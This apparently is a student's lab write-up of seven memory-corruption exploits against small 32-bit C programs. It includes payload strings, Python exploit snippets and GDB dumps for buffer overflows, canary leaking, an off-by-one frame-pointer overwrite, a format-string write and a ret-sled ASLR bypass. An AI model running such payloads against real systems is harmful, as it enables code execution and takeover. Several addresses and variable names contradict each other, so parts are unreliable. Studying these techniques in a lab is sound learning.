

# Question 1 remus



stack Diagram

...

[4] RIP Main

[4] SFP Main

[N] Compiler Padding

[4] RIP Oribit				(address:0xffffdb2c,  value: 0x80492bd)

[4] SFP Oribit			    (address:0xffffdb28)

[M] Compiler Padding

[8] buf

...

`print('A' * 20 + 0xffffdb30 + shellcode)`



# question 2 Spica

### Main Idea

The code is vulnerable because `gets(buf)` does not check the length of the input from the user, which lets an attacker write past the end of the buffer.  At the same time, the check of `size` is easily to pass. Because `size` is a signed number so we could make it a negtive number. When it comes to `if (bytes_read == 0 || size > 128)` , it could by pass the check. Simutaneously, when we us it in the `bytes_read = fread(msg, 1, size, file)`, `fread` would take a unsigned number so what we do will cause an error.



### Magic Numbers

We first determined the address of the buffer (`0xffffda48`) and the address of the rip of the `display` function (**`0xffffdadc`**). This was done by invoking GDB and setting a breakpoint at line 11.

rip     (address:0xffffdadc, value: 0x80492bd)

sfp  （address:0xffffdad8)



```bash
(gdb) b 11
Breakpoint 1 at 0x80491ee: file telemetry.c, line 11.
(gdb) r
Starting program: /home/spica/telemetry navigation

Breakpoint 1, display (path=0xffffdca3 "navigation") at telemetry.c:11
11          memset(msg, 0, 128);
(gdb) x/40x msg
0xffffda48:     0x00000001      0x00000000      0x00000002      0x00000000
0xffffda58:     0x00000000      0x00000000      0x00000000      0x08048034
0xffffda68:     0x00000020      0x00000008      0x00001000      0x00000000
0xffffda78:     0x00000000      0x0804904a      0x00000000      0x000003ea
0xffffda88:     0x000003ea      0x000003ea      0x000003ea      0xffffdc7b
0xffffda98:     0x0fcbfbfd      0x00000064      0x00000000      0x00000000
0xffffdaa8:     0x00000000      0x00000000      0x00000000      0x00000001
0xffffdab8:     0x00000000      0xffffdc6b      0x00000002      0x00000000
0xffffdac8:     0x00000000      0x00000000      0x00000000      0xffffdfe2
0xffffdad8:     0xffffdaf8      0x080492bd      0xffffdca3      0x00000000
(gdb) info frame
Stack level 0, frame at 0xffffdae0:
 eip = 0x80491ee in display (telemetry.c:11); saved eip = 0x80492bd
 called by frame at 0xffffdb10
 source language c.
 Arglist at 0xffffdad8, args: path=0xffffdca3 "navigation"
 Locals at 0xffffdad8, Previous frame's sp is 0xffffdae0
 Saved registers:
 ebp at 0xffffdad8, eip at 0xffffdadc
```

To get to the rip, we need `37*4 = 148` bytes of garbage.



### Exploit Structure

`print("\xff" + 'A' * 37*4 + 0xffffdae0 + shellcode)`

The first argument is `int8_t size` , and it should be negative. So we write `0xff`  at first. Then comes with 148 bytes of garbage `'A'`. Then it should be what we want to write in `rip`, which should be `\x30\xda\xff\xff` , a byte after the `rip`. After that, write the `SHELLCODE` and it would word.



### Exploit GDB Output

When we ran GDB after inputting the malicious exploit string, we got the following output:

```bash
(gdb) print size
$2 = -1 '\377'
(gdb) x/40x msg
0xffffda48:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffda58:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffda68:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffda78:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffda88:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffda98:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdaa8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdab8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdac8:     0x000000d2      0x41414141      0x41414141      0x41414141
0xffffdad8:     0x41414141      0xffffdae0      0xcd58326a      0x89c38980
```

After 148 bytes of garbage , the rip is overwritten with `0xffffdadc` , which points to the shellcode directly after the rip. At the same time, we can see the `size` is -1.





# question 3  Polaris

### Main Idea

The code is vulnerable because `gets(c.buffer)` does not check the length of the input from the user, which lets an attacker write past the end of the buffer.  And what we should pay attention to is that, we could not change the canary when we are trying to overflow the buffer. So we first send some garbage which ends with `"\x"` , so that we can recieve more message of memory without overwrite the canary,  then we can get the canary. After that we send garbage, canary, pending, overwrite the `rip` and the `SHELLCODE`.

p.send('A' * 16 +canary + 0xffffdb10+ shellcode)



### Magic Numbers

We first determined the address of the buffer (`0xffffdadc`) and the address of the rip of the `dehexify` function (**`0xffffdb0c`**). This was done by invoking GDB and setting a breakpoint at line 22 and 36.

Before we wirte anything to `buffer` , memory shows like this:

```bash
(gdb) b 22
Breakpoint 1 at 0x804922e: file dehexify.c, line 22.
(gdb)  b 36
Breakpoint 2 at 0x80492ea: file dehexify.c, line 36.
(gdb) r
Starting program: /home/polaris/dehexify < /tmp/tmp.NaJFIP > /tmp/tmp.ghbiDo

Breakpoint 1, dehexify () at dehexify.c:22
22          gets(c.buffer);
(gdb) x/32x &c
0xffffdadc:     0xffffdc7b      0x00000002      0x00000000      0x00000000
0xffffdaec:     0x00000000      0x00000000      0xffffdfe1      0x0804cfe8
0xffffdafc:     0x0fd4faa0      0x0804d020      0x00000000      0xffffdb18
0xffffdb0c:     0x08049341      0x00000000      0xffffdb30      0xffffdbac
0xffffdb1c:     0x0804952a      0x00000001      0x08049329      0x0804cfe8
0xffffdb2c:     0x0804952a      0x00000001      0xffffdba4      0xffffdbac
0xffffdb3c:     0x0804b000      0x00000000      0x00000000      0x08049508
0xffffdb4c:     0x0804cfe8      0x00000000      0x00000000      0x00000000
```



We can get the `rip` address first : 

The address of `rip` is `0xffffdb0`.

```bash
(gdb) info frame
Stack level 0, frame at 0xffffdb10:
 eip = 0x80492ea in dehexify (dehexify.c:36); saved eip = 0xffffdb10
 called by frame at 0x0
 source language c.
 Arglist at 0xffffdb08, args: 
 Locals at 0xffffdb08, Previous frame's sp is 0xffffdb10
 Saved registers:
  ebp at 0xffffdb08, eip at 0xffffdb0c
```



### Exploit Structure

```python
p.send('AAAAAAAAAAAA\\x' + '\n') # first send
a = p.recv(20) 				     # first recieve
can = a[13:17]					 # get canary
p.send('A' * 16 + can + '\x00' * 12 + '\x10\xdb\xff\xff' + SHELLCODE)						# second send
```

What we can see is that we need to wirte 12 bytes of garbage and a `"\x"` so that we can bypass the canary without overwrite it. At the same time, we can copy it into the `[13:17]` of what we recieve. On the second time, we would write 16 bytes of garbage and canary, then 12 bytes of peding (it better to be all `"\00"` because the loop will end only if it reaches a `"\00"`). What follows it should be the address of `SHELLCODE`, overwriting the `rip`. And it should be `\x10\xdb\xff\xff`. At the last, it should be the `SHELLCODE`.



### Exploit GDB Output

After the firt time we send (12 bytes of garbage and `\x`), the memory looks like this:

frome which we could tell the canary is ` 0x17cd74f6`

```bash
(gdb) x/40x &c
0xffffdadc:     0x41414141      0x41414141      0x41414141      0xcd74f6b1
0xffffdaec:     0x04d02017      0x41414108      0x41414141      0x0800785c
0xffffdafc:     0x17cd74f6      0x0804d020      0x00000000      0xffffdb18
0xffffdb0c:     0x08049341      0x00000000      0xffffdb30      0xffffdbac
0xffffdb1c:     0x0804952a      0x00000001      0x08049329      0x0804cfe8
0xffffdb2c:     0x0804952a      0x00000001      0xffffdba4      0xffffdbac
0xffffdb3c:     0x0804b000      0x00000000      0x00000000      0x08049508
0xffffdb4c:     0x0804cfe8      0x00000000      0x00000000      0x00000000
0xffffdb5c:     0x08049097      0x08049329      0x00000001      0xffffdba4
0xffffdb6c:     0x08049000      0x0804a489      0x00000000      0x00000000
```



Then, we send what we want to exploit the program. The second time we send what we want and rewrite the `rip` with the address of `SHELLCODE`, and the memory after recieving what we send should be like this:

```bash
(gdb) x/40x &c
0xffffdadc:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdaec:     0x17cd74f6      0x41414141      0x41414141      0x41414141
0xffffdafc:     0x17cd74f6      0x00000000      0x00000000      0x00000000
0xffffdb0c:     0xffffdb10      0xdb31c031      0xd231c931      0xb05b32eb
0xffffdb1c:     0xcdc93105      0xebc68980      0x3101b006      0x8980cddb
0xffffdb2c:     0x8303b0f3      0x0c8d01ec      0xcd01b224      0x39db3180
0xffffdb3c:     0xb0e674c3      0xb202b304      0x8380cd01      0xdfeb01c4
0xffffdb4c:     0xffffc9e8      0x414552ff      0x00454d44      0x00000000
0xffffdb5c:     0x08049097      0x08049329      0x00000001      0xffffdba4
0xffffdb6c:     0x08049000      0x0804a489      0x00000000      0x00000000
```





# question 4  Vega

### Main idea

We are going to write the `SHELLCODE` into the environment arguments.

We need to get the address of `SHELLCODE` put it in the `buf`. Then rewrite the last byte of `sfp`, and it wold jump to the address of `SHELLCODE`.



### Magic number

The address of `SHELLCODE` is `0xffffdf9c` which is to be write at the start of `buf` minus 4. (It don't have to be at the begining, it could be anywhere inside the `buf`). 

```bash
(gdb) x /40x environ[4]
0xffffdf98:     0x3d474745      0xcd58326a      0x89c38980      0x58476ac1
0xffffdfa8:     0xc03180cd      0x692d6850      0xe2896969      0x6d2b6850
0xffffdfb8:     0xe1896d6d      0x2f2f6850      0x2f686873      0x896e6962
0xffffdfc8:     0x515250e3      0x31e18953      0xcd0bb0d2      0x57500080
0xffffdfd8:     0x682f3d44      0x2f656d6f      0x61676576      0x6f682f00
0xffffdfe8:     0x762f656d      0x2f616765      0x70696c66      0x00726570
0xffffdff8:     0x00000000      0x00000000      0xffffe000
```



We want to write the address of `SHELLCODE` at the begining of `buf`, which is `0xffffda4c`. We need to sub 4 because it would pop to get the address of new `rip`.

```
(gdb) x/40x buf
0xffffda50:     0x00000000      0x00000001      0x00000000      0xffffdc0b
0xffffda60:     0x00000002      0x00000000      0x00000000      0x00000000
0xffffda70:     0x00000000      0xffffdfe5      0xf7ffc540      0xf7ffc000
0xffffda80:     0x00000000      0x00000000      0x00000000      0x00000000
0xffffda90:     0xffffda9c      0x0804927a      0xffffdc37      0xffffdaa8
0xffffdaa0:     0x0804929e      0xffffdc37      0xffffdb30      0x0804946f
0xffffdab0:     0x00000002      0xffffdb24      0xffffdb30      0x0804a000
0xffffdac0:     0x00000000      0x00000000      0x0804944d      0x0804bfe8
0xffffdad0:     0x00000000      0x00000000      0x00000000      0x08049097
0xffffdae0:     0x08049280      0x00000002      0xffffdb24      0x08049000
```



### Exploit Structure

By leveraging a one-off overflow, the last byte of the `sfp` (stack frame pointer) for the `invoke` function is modified so that the value stored in the `sfp` points to the address of the shellcode minus 4. This way, when the `sfp` executes the `pop` instruction and pops the `rip` (return address), a fake `rip` is created, causing it to fetch the address of the shellcode, thereby executing the `SHELLCODE`.

The address of the shellcode is `0xffffdf9c`, which needs to be XORed with `0x20`, and we are going to get `0xdfdfffbc`.

And to fill up the `buf`, we still need 60 bytes of garbage.

Then the last byte is to overflow the `buf` and change the address of `rip`. The starting address of `buf` is `0xffffda50`, so the values to XOR should be `0x4c` and `0x20`, and we are going to get `0x6c`.

So the message should be :

` '\xbc\xff\xdf\xdf' + 'A' * 60 + '\x6c'`



### Exploit GDB Output

After what we do, the memory should be like this :

```bash
(gdb) x/40x buf
0xffffda50:     0xffffdf9c      0x61616161      0x61616161      0x61616161
0xffffda60:     0x61616161      0x61616161      0x61616161      0x61616161
0xffffda70:     0x61616161      0x61616161      0x61616161      0x61616161
0xffffda80:     0x61616161      0x61616161      0x61616161      0x61616161
0xffffda90:     0xffffda4c      0x0804927a      0xffffdc37      0xffffdaa8
0xffffdaa0:     0x0804929e      0xffffdc37      0xffffdb30      0x0804946f
0xffffdab0:     0x00000002      0xffffdb24      0xffffdb30      0x0804a000
0xffffdac0:     0x00000000      0x00000000      0x0804944d      0x0804bfe8
0xffffdad0:     0x00000000      0x00000000      0x00000000      0x08049097
0xffffdae0:     0x08049280      0x00000002      0xffffdb24      0x08049000
```





# question 5  Deneb

### Main idea

We should frist write a little things in`hack` to avoid the check of `file_is_too_big` function. Then we need to rewrite the things in `hack` with what we want. 



### Magic Numbers

First, we can get the address of `rip` (which is `0xffffdb2c`):

```bash
(gdb) info frame
Stack level 0, frame at 0xffffdb30:
 eip = 0x8049238 in read_file (orbit.c:32); saved eip = 0x804939c
 called by frame at 0xffffdb40
 source language c.
 Arglist at 0xffffdb28, args: 
 Locals at 0xffffdb28, Previous frame's sp is 0xffffdb30
 Saved registers:
  ebp at 0xffffdb28, eip at 0xffffdb2c
```

Second, we should know the address of `buf` (which is `0xffffda98`) :

```bash
(gdb) p &buf
$1 = (char (*)[128]) 0xffffda98
```

And the memory looks like:

```bash
(gdb) x/40x &buf
0xffffda98:     0x00000020      0x00000008      0x00001000      0x00000000
0xffffdaa8:     0x00000000      0x0804904a      0x00000000      0x000003ed
0xffffdab8:     0x000003ed      0x000003ed      0x000003ed      0xffffdc9b
0xffffdac8:     0x0fcbfbfd      0x00000064      0x00000000      0x00000000
0xffffdad8:     0x00000000      0x00000000      0x00000000      0x00000001
0xffffdae8:     0x00000000      0xffffdc8b      0x00000002      0x00000000
0xffffdaf8:     0x00000000      0x00000000      0x00000000      0xffffdfe6
0xffffdb08:     0xf7ffc540      0xf7ffc000      0x00000000      0x00000000
0xffffdb18:     0x00000000      0x00000000      0x00000000      0x00000000
0xffffdb28:     0xffffdb38      0x0804939c      0x00000001      0x08049391
```



### Exploit Structure

We need to write what we need after the check. And what we need is 148 bytes of garbage + the address of `SHELLCODE`  (rewrite `rip`) + `SHELLCODE`.

At the same time, change the number of bytes we want.

```python
with open('hack', 'w', encoding='latin1') as f:
    f.write('A' * 16)

p.start()

assert p.recv(30) == 'How many bytes should I read? '

with open('hack', 'w', encoding = 'latin1') as f:
    f.write('A' * 148 + '\x30\xdb\xff\xff' + SHELLCODE)

p.send("1000\n")
```



### Exploit GDB Output

After what we do, we can see the memory like this:

```bash
(gdb) x/40x &buf
0xffffda98:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdaa8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdab8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdac8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdad8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdae8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdaf8:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdb08:     0x41414141      0x41414141      0x41414141      0x41414141
0xffffdb18:     0x000000e0      0x41414141      0x41414141      0x41414141
0xffffdb28:     0x41414141      0xffffdb30      0xdb31c031      0xd231c931
```





# question 6  Antares

### Main idea

- First we should get the address of `rip` and `SHELLCODE`. 
- Then we find out the vulnerable function of `printf` exist and how we can exploit it. 

` "A A A A _ _ _ _ A A A A _ _ _ _"+"%c" * 15 + "%<k>u" + "%hn" +"%<k>u"+ "%hn" `

- The first 4 character and second 4 character  should be two parts of the address of `rip`. So that we can use `"%hn"` to write to the certain. 
- The `"%c" * 15` is that we should move the pointer up to the start of `buf`. 15 is the substraction of "the pointer of `buf`" and "the start address of `buf`".
- `"%<k>u"` is used to take up space so that it will be enough characters when `"%hn"` works. We need "two parts of the address of `SHELLCODE`" of characters, which is too many to type except using `"%<k>u"` to take up space.
- `"%hn"` is used to write the address of `SHELLCODE` to the `rip`.



### Magic Numbers

First, we are going to get the address of `rip` :  (which is `0xffffda2c`)

```bash
(gdb) info frame
Stack level 0, frame at 0xffffda30:
 eip = 0x80491eb in calibrate (calibrate.c:7); saved eip = 0x804928f
 called by frame at 0xffffdae0
 source language c.
 Arglist at 0xffffda28, args: buf=0xffffda40 ""
 Locals at 0xffffda28, Previous frame's sp is 0xffffda30
 Saved registers:
  ebp at 0xffffda28, eip at 0xffffda2c
```



Find the address of `SHELLCODE`: (which is `0xffffdc70`)

```bash
(gdb) print argc
$3 = 2
(gdb) print argv[1]
$4 = 0xffffdc70 "j2X̀\211É\301jGX̀1\300Ph-iii\211\342Ph+mmm\211\341Ph//shh/bin\211\343PRQS\211\341\061Ұ\v̀"
(gdb) x/4bx argv[1]
0xffffdc70:     0x6a    0x32    0x58    0xcd
```



### Exploit Structure

- First, the address of `rip`  is `0xffffda2c` , so the first word consumed by `"%hn"` should be `0xffffda2c`  and the second should be that plus 2.
- The substraction of "the pointer of `buf`" and "the start address of `buf`" is 15, so we need 15 `"%c"` characters.( `0xffffda40` - `0xffffda00` ) /4 = 15.
- `FIRST_HALF` and `LAST_HALF` are the two parts of the address of `SHELLCODE`, which should be `0xffff` and `0xdc70`.
- To make sure there are FIRST_HALF and SECOND_HALF numbers of characters in total, we need to substract the characters that have already use.



### Exploit GDB Output

After what we do, the memory shows like :

```bash
(gdb) x /80x 0xffffda00
0xffffda00:     0xffffda40      0x00000080      0x08050020      0x080493c5
0xffffda10:     0x00000000      0x00000000      0x00000001      0x00000000
0xffffda20:     0x00000002      0x00000000      0xffffdac8      0x0804928f
0xffffda30:     0xffffda40      0x08048034      0x00000020      0x00000008
0xffffda40:     0x41414141      0xffffda2c      0x41414141      0xffffda2e
0xffffda50:     0x63256325      0x63256325      0x63256325      0x63256325
0xffffda60:     0x63256325      0x63256325      0x63256325      0x35256325
0xffffda70:     0x31303436      0x6e682575      0x30313925      0x68257533
0xffffda80:     0x00000a6e      0x00000001      0x00000000      0xffffdc3b
0xffffda90:     0x00000002      0x00000000      0x00000000      0x00000000
0xffffdaa0:     0x00000000      0xffffdfe0      0xf7ffc540      0xf7ffc000
0xffffdab0:     0x00000000      0x00000000      0x00000000      0x00000000
0xffffdac0:     0x00000000      0xffffdae0      0xffffdb60      0x08049466
0xffffdad0:     0x00000002      0x0804926c      0x0804ffe8      0x08049466
0xffffdae0:     0x00000002      0xffffdb54      0xffffdb60      0x0804e04e
0xffffdaf0:     0x00000000      0x00000000      0x08049444      0x0804ffe8
0xffffdb00:     0x00000000      0x00000000      0x00000000      0x08049097
0xffffdb10:     0x0804926c      0x00000002      0xffffdb54      0x08049000
0xffffdb20:     0x0804de89      0x00000000      0x00000000      0x00000000
0xffffdb30:     0x00000000      0x0804906b      0x00000000      0x08049065
```



# Question 7  Rigel

### Main idea

First we should get the canary like what we do in the question 3. Then we need to fill up the buf with `ROP`, then write `SHELLCODE`. After that, write `ret` until we get an address which has the value of the address inside `buf`.

Things would go on like:

`ROP * (len(buf) - byte_sent_first_time - len(SHELLCODE)) + SHELLCODE + canary + ret * num`

- `buf` is consist of : things we send the first time + `ROP` * some + `SHELLCODE`.
- When the function `secure_gets` return, the `rip` is overwritted with the address of `ret` ( we get it from `printf` function).
- It would pop `ret` out and search for the new `rip` and get another `ret`...  (Things would happen 4 times in this question)
- Until it get to the address inside `buf`. It would run the code in `buf`. Everything is ROP` as we write, so it will move to next line and do nothing.
- Until it get to the `SHELLCODE` and it would run `SHELLCODE` as expect.



### Magic number

First, count out which part is the canary and the address of `printf` function.

The part of canary is [65:73] and the part of `printf` pointer is [107:117].

```bash
Non-executable pages check failed!
Canary passed: canary val = 0x53366eb4
ASLR passed  : printf located at 0xf7f8e0ea
```



Second, we need to see the substraction between the pointer of `printf` and `ret`. (It is 41)

```bash
(gdb) disas printf
Dump of assembler code for function printf:
   0xf7ecd0ea <+0>:     push   %ebx
   0xf7ecd0eb <+1>:     call   0xf7e95774
   0xf7ecd0f0 <+6>:     add    $0x4ae98,%ebx
   0xf7ecd0f6 <+12>:    sub    $0x8,%esp
   0xf7ecd0f9 <+15>:    lea    0x14(%esp),%eax
   0xf7ecd0fd <+19>:    push   %edx
   0xf7ecd0fe <+20>:    push   %eax
   0xf7ecd0ff <+21>:    push   0x18(%esp)
   0xf7ecd103 <+25>:    lea    0x238(%ebx),%eax
   0xf7ecd109 <+31>:    push   %eax
   0xf7ecd10a <+32>:    call   0xf7ecf36a <vfprintf>
   0xf7ecd10f <+37>:    add    $0x18,%esp
   0xf7ecd112 <+40>:    pop    %ebx
   0xf7ecd113 <+41>:    r
```



Third, the `ROP` is '\x90' .

Forth, everytime we use `p.send()` , we are writing things into `buf`. So the second time we write `msg`, we should wirte `len(buf) - first_time_we_write - len(SHELLCODE)`. It is 246. (We write 10 `\xff` the first time).



### Exploit Structure

- Send whatever to get canary and the `printf` pointer.

- Recieve the things we get and split the `recv` to get canary and `printf` pointer.

  ```python
  recv = p.recv(120)
  canary = recv[65:73]
  p_r = recv[107:117]
  ```

- Change the format of canary and pa from string of char into int, and use the `int_to_bytes` function to trun them into bytes. Do not forget to plus 41 when changing the `printf` function.

  ```python
  canary = recv[65:73]
  p_r = recv[107:117]
  
  canary = int_to_bytes(int(canary,16))
  p_r = int_to_bytes(int(pa,16)+41)
  ```

- Struct `msg` we need to send. `ROP` + `SHELLCODE` + canary + `ret`

  ```python
  msg = '\x90'*(246 - len(SHELLCODE))+SHELLCODE+canary+pa*4
  ```

- Start to interact and send the `msg`.

  ```python
  p.start()
  print(msg)
  p.send(msg)
  ```




### Exploit GDB Output

Before we send anything :

```bash
x/100x buf
0xfff6fb6c:     0xf7e73000      0x8683fbf8      0xf7ecb706      0x00000000
0xfff6fb7c:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fb8c:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fb9c:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fbac:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fbbc:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fbcc:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fbdc:     0x00000000      0x00000000      0x00000000      0x00000000
0xfff6fbec:     0x00000000      0x00000000      0x00000000      0x10000000
0xfff6fbfc:     0x00000000      0xf7f0d0ac      0xf7f0cc84      0xf7ecb797
0xfff6fc0c:     0x56601fa4      0xfff6fd44      0x00000001      0x56601fa4
0xfff6fc1c:     0xf7ecfc96      0x00000000      0xfff6fc3c      0x00003fa4
0xfff6fc2c:     0x00000000      0x00000358      0x00000218      0x00000000
0xfff6fc3c:     0x000003ef      0xffffffff      0x00000000      0x000000cc
0xfff6fc4c:     0x00000000      0x00001711      0x00000000      0xf7ecfc4b
0xfff6fc5c:     0xf7ecfb59      0x000000cc      0x000003ef      0xffffffff
0xfff6fc6c:     0xc0887280      0xf7f0d0e4      0x56601fa4      0xfff6fcb8
0xfff6fc7c:     0x565ff689      0xfff6fca4      0xffffffff      0xf7ecf4a7
0xfff6fc8c:     0x565ff663      0x00000000      0x00000000      0xfff6fd44
0xfff6fc9c:     0x00000001      0x00000000      0x00000001      0xfff6fca4
0xfff6fcac:     0xc0887280      0xfff6fcd0      0xf7f0af88      0xfff6fd4c
0xfff6fcbc:     0xf7e8fdc3      0xfff6fd44      0x00000001      0x00000000
0xfff6fccc:     0xf7e8fdc3      0x00000001      0xfff6fd44      0xfff6fd4c
0xfff6fcdc:     0xf7f0d0a4      0x00000000      0x00000000      0xf7e8fda1
0xfff6fcec:     0x56601fa4      0xf7f0ca20      0xf7f0cc40      0x00000000
```



After we send :

```bash
(gdb) x/100x buf
0xffd4530c:     0xffffffff      0xffffffff      0x9090ffff      0x90909090
0xffd4531c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4532c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4533c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4534c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4535c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4536c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4537c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4538c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd4539c:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd453ac:     0x90909090      0x90909090      0x90909090      0x90909090
0xffd453bc:     0x90909090      0x90909090      0xdb31c031      0xd231c931
0xffd453cc:     0xb05b32eb      0xcdc93105      0xebc68980      0x3101b006
0xffd453dc:     0x8980cddb      0x8303b0f3      0x0c8d01ec      0xcd01b224
0xffd453ec:     0x39db3180      0xb0e674c3      0xb202b304      0x8380cd01
0xffd453fc:     0xdfeb01c4      0xffffc9e8      0x414552ff      0x00454d44
0xffd4540c:     0x9ae3bb98      0xf7eed113      0xf7eed113      0xf7eed113
0xffd4541c:     0xf7eed113      0xffd45400      0xffffffff      0xf7efc4a7
0xffd4542c:     0x56629663      0x00000000      0x00000000      0xffd454e4
0xffd4543c:     0x00000001      0x00000000      0x00000001      0xffd45444
0xffd4544c:     0x9ae3bb98      0xffd45470      0xf7f37f88      0xffd454ec
0xffd4545c:     0xf7ebcdc3      0xffd454e4      0x00000001      0x00000000
0xffd4546c:     0xf7ebcdc3      0x00000001      0xffd454e4      0xffd454ec
0xffd4547c:     0xf7f3a0a4      0x00000000      0x00000000      0xf7ebcda1
0xffd4548c:     0x5662bfa4      0xf7f39a20      0xf7f39c40      0x00000000
```

